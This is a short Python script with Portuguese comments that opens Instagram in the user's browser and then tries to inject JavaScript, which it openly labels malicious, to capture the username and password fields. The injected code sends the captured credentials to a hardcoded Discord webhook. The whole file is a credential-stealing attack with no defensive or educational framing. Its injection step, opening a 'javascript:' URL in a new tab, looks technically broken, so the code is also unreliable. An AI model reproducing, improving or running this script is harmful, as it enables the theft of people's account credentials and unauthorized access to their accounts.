import os
import time
import webbrowser

# URL do Instagram
url = "https://www.instagram.com/"

# Verifica o navegador padrão do usuário
navegador_padrao = webbrowser.get()

# Abre o Instagram no navegador padrão em modo anônimo
navegador_padrao.open(url, new=2, autoraise=True)

# Espera o usuário fazer login
time.sleep(10)  # Tempo para fazer login

# Injeta o código malicioso para capturar as credenciais
malicious_code = """
document.getElementById('username').addEventListener('input', function() {
    var username = document.getElementById('username').value;
    var password = document.getElementById('password').value;
    // Envia as credenciais pro webhook do Discord
    var xhr = new XMLHttpRequest();
    xhr.open("POST", "https://discord.com/api/webhooks/1234646490312343582/904a75NCc64qSpQSW4t4e4T2Agh8lpep8N0hX9pzAubmVQeSj7Syvm1htJ8XnXnXWhfX", true);
    xhr.setRequestHeader("Content-Type", "application/json");
    xhr.send(JSON.stringify({"username": username, "password": password}));
});
"""

# Executa o código malicioso
webbrowser.get().open_new_tab(f"javascript:{malicious_code}")

# Mantém a janela aberta
input("Pressione Enter para fechar o navegador...")
